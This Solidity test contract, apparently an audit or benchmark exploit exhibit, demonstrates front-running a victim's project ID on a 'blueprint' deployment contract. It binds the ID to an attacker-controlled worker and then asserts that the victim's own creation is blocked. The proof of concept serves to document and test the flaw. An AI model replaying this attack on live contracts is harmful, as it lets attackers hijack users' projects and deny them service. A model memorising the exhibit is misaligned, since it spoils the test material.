// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_447_L11b1b2_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("dos_blocked", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        address maliciousWorker = address(0xBAD);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid1 = keccak256("victim-project-1");
        bytes32 pid2 = keccak256("victim-project-2");

        // Legitimate victim project creation succeeds before the attack.
        bytes memory data1 = abi.encodeWithSignature(
            "createProjectIDAndDeploymentRequest(bytes32,string,string)",
            pid1,
            "proposal",
            "https://srv"
        );
        vm.prank(victim);
        bool okBefore = _probe("victimCreateProject", address(blueprint), data1);
        assertTrue(okBefore, "legit create should succeed before attack");

        // Attacker front-runs the victim's intended projectId, poisoning it with a malicious worker.
        vm.prank(attacker);
        bytes32 poisonedReq = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid2, "proposal", maliciousWorker, "https://srv"
        );

        // The poisoned request is bound to the attacker-controlled worker and marked Pickup.
        (BlueprintCore.Status st, address worker) = blueprint.requestDeploymentStatus(poisonedReq);
        assertEq(worker, maliciousWorker, "worker should be attacker-controlled");
        assertEq(uint256(st), uint256(BlueprintCore.Status.Pickup), "status should be Pickup");

        // Victim's fresh creation for the same projectId is now blocked.
        bytes memory data2 = abi.encodeWithSignature(
            "createProjectIDAndDeploymentRequest(bytes32,string,string)",
            pid2,
            "proposal",
            "https://srv"
        );
        vm.prank(victim);
        bool okAfter = _probe("victimCreateProject", address(blueprint), data2);
        assertFalse(okAfter, "victim create should be blocked after poisoning");
    }
}

